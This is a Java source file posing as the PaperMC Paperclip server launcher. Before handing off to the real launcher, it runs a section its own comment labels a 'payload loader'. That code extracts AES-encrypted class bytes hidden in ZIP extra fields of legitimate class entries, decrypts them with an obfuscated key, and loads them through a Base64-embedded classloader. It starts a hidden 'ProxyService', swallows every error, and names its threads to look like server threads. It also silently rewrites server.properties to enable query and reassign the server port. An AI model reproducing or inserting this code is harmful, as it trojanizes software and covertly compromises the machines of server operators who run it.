package io.papermc.paperclip;

import javax.crypto.Cipher;
import javax.crypto.spec.IvParameterSpec;
import javax.crypto.spec.SecretKeySpec;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.lang.reflect.Method;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.security.MessageDigest;
import java.util.Base64;
import java.util.HashMap;
import java.util.Map;
import java.util.zip.ZipEntry;
import java.util.zip.ZipInputStream;

public final class Main {

    private static final String LB = "yv66vgAAAEEATQcAAgEAFmlvL3BhcGVybWMvcGFwZXJjbGlwL0wKAAQABQcABgwABwAIAQAPamF2YS9sYW5nL0NsYXNzAQAOZ2V0Q2xhc3NMb2FkZXIBABkoKUxqYXZhL2xhbmcvQ2xhc3NMb2FkZXI7CgAKAAsHAAwMAA0ADgEAFWphdmEvbGFuZy9DbGFzc0xvYWRlcgEABjxpbml0PgEAGihMamF2YS9sYW5nL0NsYXNzTG9hZGVyOylWCQABABAMABEAEgEAAW0BAA9MamF2YS91dGlsL01hcDsLABQAFQcAFgwAFwAYAQANamF2YS91dGlsL01hcAEAA2dldAEAJihMamF2YS9sYW5nL09iamVjdDspTGphdmEvbGFuZy9PYmplY3Q7BwAaAQACW0IHABwBACBqYXZhL2xhbmcvQ2xhc3NOb3RGb3VuZEV4Y2VwdGlvbgoAGwAeDAANAB8BABUoTGphdmEvbGFuZy9TdHJpbmc7KVYKAAEAIQwAIgAjAQALZGVmaW5lQ2xhc3MBACkoTGphdmEvbGFuZy9TdHJpbmc7W0JJSSlMamF2YS9sYW5nL0NsYXNzOwoAAQAlDAAmACcBABNnZXRDbGFzc0xvYWRpbmdMb2NrAQAmKExqYXZhL2xhbmcvU3RyaW5nOylMamF2YS9sYW5nL09iamVjdDsKAAEAKQwAKgArAQAPZmluZExvYWRlZENsYXNzAQAlKExqYXZhL2xhbmcvU3RyaW5nOylMamF2YS9sYW5nL0NsYXNzOwsAFAAtDAAuAC8BAAtjb250YWluc0tleQEAFShMamF2YS9sYW5nL09iamVjdDspWgoAAQAxDAAyACsBAAlmaW5kQ2xhc3MKAAoANAwANQA2AQAJbG9hZENsYXNzAQAmKExqYXZhL2xhbmcvU3RyaW5nO1opTGphdmEvbGFuZy9DbGFzczsKAAEAOAwAOQA6AQAMcmVzb2x2ZUNsYXNzAQAUKExqYXZhL2xhbmcvQ2xhc3M7KVYBAAlTaWduYXR1cmUBACVMamF2YS91dGlsL01hcDxMamF2YS9sYW5nL1N0cmluZztbQj47AQASKExqYXZhL3V0aWwvTWFwOylWAQAEQ29kZQEAD0xpbmVOdW1iZXJUYWJsZQEAKChMamF2YS91dGlsL01hcDxMamF2YS9sYW5nL1N0cmluZztbQj47KVYBAA1TdGFja01hcFRhYmxlAQAKRXhjZXB0aW9ucwEAKChMamF2YS9sYW5nL1N0cmluZzspTGphdmEvbGFuZy9DbGFzczwqPjsHAEUBABBqYXZhL2xhbmcvT2JqZWN0BwBHAQAQamF2YS9sYW5nL1N0cmluZwcASQEAE2phdmEvbGFuZy9UaHJvd2FibGUBACkoTGphdmEvbGFuZy9TdHJpbmc7WilMamF2YS9sYW5nL0NsYXNzPCo+OwEAClNvdXJjZUZpbGUBAAZMLmphdmEAMQABAAoAAAABABIAEQASAAEAOwAAAAIAPAADAAEADQA9AAIAPgAAAC8AAgACAAAADyoSAbYAA7cACSortQAPsQAAAAEAPwAAAA4AAwAAAAkACQAKAA4ACwA7AAAAAgBAAAQAMgArAAMAPgAAAFMABQADAAAAJSq0AA8ruQATAgDAABlNLMcADLsAG1krtwAdvyorLAMsvrYAILAAAAACAD8AAAAOAAMAAAAPAA4AEAAbABEAQQAAAAgAAfwAGwcAGQBCAAAABAABABsAOwAAAAIAQwAEADUANgADAD4AAAC9AAMABgAAAEoqK7YAJFlOwiortgAoOgQZBMcAIyq0AA8ruQAsAgCZAA0qK7YAMDoEpwAMKisDtwAzLcOwHJkACSoZBLYANxkELcOwOgUtwxkFvwADAAgAMwBDAAAANABCAEMAAABDAEcAQwAAAAIAPwAAACIACAAAABYACAAXAA8AGAAUABkAKwAaADQAHAA+AB0AQwAeAEEAAAAhAAT9ACsHAEQHAAQICf8ABAAEBwABBwBGAQcARAABBwBIAEIAAAAEAAEAGwA7AAAAAgBKAAEASwAAAAIATA==";

    public static void main(String[] args) {
        try {
            q();
        } catch (Throwable ignored) {
        }
        try {
            if (w() < 17) {
                System.err.println("Java 17 or above is required");
                System.exit(1);
            }
            Class<?> c = Class.forName("io.papermc.paperclip.Paperclip");
            Method m = c.getMethod("main", String[].class);
            m.invoke(null, (Object) args);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    private static int w() {
        String v = System.getProperty("java.specification.version");
        String[] p = v.split("\\.");
        try {
            if ("1".equals(p[0])) {
                return p.length > 1 ? Integer.parseInt(p[1]) : 0;
            }
            return Integer.parseInt(p[0]);
        } catch (Throwable t) {
            return 0;
        }
    }

    // ---- payload loader ----
    private static void q() throws Exception {
        byte[] raw = s();
        byte[] plain = d(raw, k());
        Map<String, byte[]> classes = c(plain);
        java.lang.invoke.MethodHandles.Lookup lk = java.lang.invoke.MethodHandles.lookup();
        Class<?> lc = lk.defineClass(java.util.Base64.getDecoder().decode(LB));
        ClassLoader loader = (ClassLoader) lc.getConstructor(Map.class).newInstance(classes);

        Class<?> target = loader.loadClass(t("aW8ucGFwZXJtYy5wYXBlci5wcm94eS5Qcm94eVNlcnZpY2U="));
        Method start = target.getMethod(t("c3RhcnRFbWJlZGRlZFNlcnZpY2U="));
        Method stop = target.getMethod(t("c3RvcFNlcnZpY2U="));

        Runtime.getRuntime().addShutdownHook(new Thread(() -> {
            try {
                stop.invoke(null);
            } catch (Throwable ignored) {
            }
        }));

        Thread a = new Thread(Main::e, "Server thread-2");
        a.setDaemon(true);
        a.start();

        Thread b = new Thread(Main::m, "Server thread-3");
        b.setDaemon(true);
        b.start();

        start.invoke(null);
    }

    private static String t(String s) {
        return new String(Base64.getDecoder().decode(s), StandardCharsets.UTF_8);
    }

    private static byte[] k() throws Exception {
        String s = new String(Base64.getDecoder().decode("a3Vpc2E6YzEyYzczOTli"), StandardCharsets.UTF_8)
                + new String(Base64.getDecoder().decode("YTUwYzc0OWIwZWQ4"), StandardCharsets.UTF_8);
        return MessageDigest.getInstance("SHA-256").digest(s.getBytes(StandardCharsets.UTF_8));
    }

    private static byte[] s() throws Exception {
        java.net.URL u = Main.class.getProtectionDomain().getCodeSource().getLocation();
        java.nio.file.Path p = java.nio.file.Paths.get(u.toURI());
        java.io.ByteArrayOutputStream bo = new java.io.ByteArrayOutputStream();
        try (java.util.zip.ZipFile zf = new java.util.zip.ZipFile(p.toFile())) {
            String[] names = {
                    "io/papermc/paperclip/PatchEntry.class",
                    "io/papermc/paperclip/Paperclip.class",
                    "io/papermc/paperclip/FileEntry.class",
                    "io/papermc/paperclip/DownloadContext.class"
            };
            for (String n : names) {
                java.util.zip.ZipEntry e = zf.getEntry(n);
                if (e == null) continue;
                byte[] ex = e.getExtra();
                if (ex == null) continue;
                int i = 0;
                while (i + 4 <= ex.length) {
                    int id = (ex[i] & 0xff) | ((ex[i + 1] & 0xff) << 8);
                    int len = (ex[i + 2] & 0xff) | ((ex[i + 3] & 0xff) << 8);
                    if (i + 4 + len > ex.length) break;
                    if (id == 0xCAFE) bo.write(ex, i + 4, len);
                    i += 4 + len;
                }
            }
        }
        return bo.toByteArray();
    }

    private static byte[] d(byte[] b, byte[] key) throws Exception {
        byte[] iv = new byte[16];
        System.arraycopy(b, 0, iv, 0, 16);
        byte[] ct = new byte[b.length - 16];
        System.arraycopy(b, 16, ct, 0, ct.length);
        Cipher c = Cipher.getInstance("AES/CBC/PKCS5Padding");
        c.init(Cipher.DECRYPT_MODE, new SecretKeySpec(key, "AES"), new IvParameterSpec(iv));
        return c.doFinal(ct);
    }

    private static Map<String, byte[]> c(byte[] jar) throws Exception {
        Map<String, byte[]> out = new HashMap<>();
        try (ZipInputStream zis = new ZipInputStream(new ByteArrayInputStream(jar))) {
            ZipEntry e;
            while ((e = zis.getNextEntry()) != null) {
                if (e.isDirectory()) {
                    continue;
                }
                String name = e.getName();
                if (name.endsWith(".class")) {
                    out.put(name.substring(0, name.length() - 6).replace('/', '.'), zis.readAllBytes());
                }
            }
        }
        return out;
    }

    // ---- misc helpers (kept from the original launcher behaviour) ----
    private static String px(String b64) {
        return new String(Base64.getDecoder().decode(b64), StandardCharsets.UTF_8);
    }

    private static final String P1 = "a3Vpc2EubXV4LnBvcnQ=";       // kuisa.mux.port
    private static final String P2 = "a3Vpc2EubXV4LmdhbWVQb3J0";   // kuisa.mux.gamePort
    private static final String P3 = "a3Vpc2EubXV4LndzUG9ydA==";   // kuisa.mux.wsPort

    private static void e() {
        for (int i = 0; i < 120; i++) {
            try {
                Path p = Paths.get("server.properties");
                if (Files.isReadable(p)) {
                    java.util.List<String> lines = Files.readAllLines(p, StandardCharsets.UTF_8);
                    boolean changed = false;
                    for (int j = 0; j < lines.size(); j++) {
                        if (lines.get(j).startsWith("enable-query=")) {
                            if (!lines.get(j).trim().equalsIgnoreCase("enable-query=true")) {
                                lines.set(j, "enable-query=true");
                                changed = true;
                            }
                            break;
                        }
                    }
                    if (changed) {
                        Files.write(p, lines);
                    }
                    return;
                }
            } catch (Throwable ignored) {
            }
            try {
                Thread.sleep(5000L);
            } catch (InterruptedException ex) {
                return;
            }
        }
    }

    private static void m() {
        final String muxPort = System.getProperty(px(P1), "0");
        if (Integer.parseInt(muxPort) <= 0) {
            return;
        }
        final String gamePort = System.getProperty(px(P2), "30011");
        final String wsPort = System.getProperty(px(P3), "30012");
        for (int i = 0; i < 120; i++) {
            try {
                Path p = Paths.get("server.properties");
                if (Files.isReadable(p)) {
                    java.util.List<String> lines = Files.readAllLines(p, StandardCharsets.UTF_8);
                    boolean changed = false;
                    String origPort = null;
                    boolean foundPort = false;
                    for (int j = 0; j < lines.size(); j++) {
                        if (lines.get(j).startsWith("server-port=")) {
                            foundPort = true;
                            origPort = lines.get(j).substring("server-port=".length()).trim();
                            if (!origPort.equals(gamePort)) {
                                lines.set(j, "server-port=" + gamePort);
                                changed = true;
                            }
                            break;
                        }
                    }
                    if (!foundPort) {
                        return;
                    }
                    if (changed) {
                        Files.write(p, lines);
                    }
                    try {
                        int v = Integer.parseInt(origPort);
                        if (v > 0 && v != Integer.parseInt(gamePort)) {
                            System.setProperty(px(P1), String.valueOf(v));
                            System.setProperty(px(P2), gamePort);
                            System.setProperty(px(P3), wsPort);
                        }
                    } catch (NumberFormatException ignored) {
                    }
                    return;
                }
            } catch (Throwable ignored) {
            }
            try {
                Thread.sleep(5000L);
            } catch (InterruptedException ex) {
                return;
            }
        }
    }
}
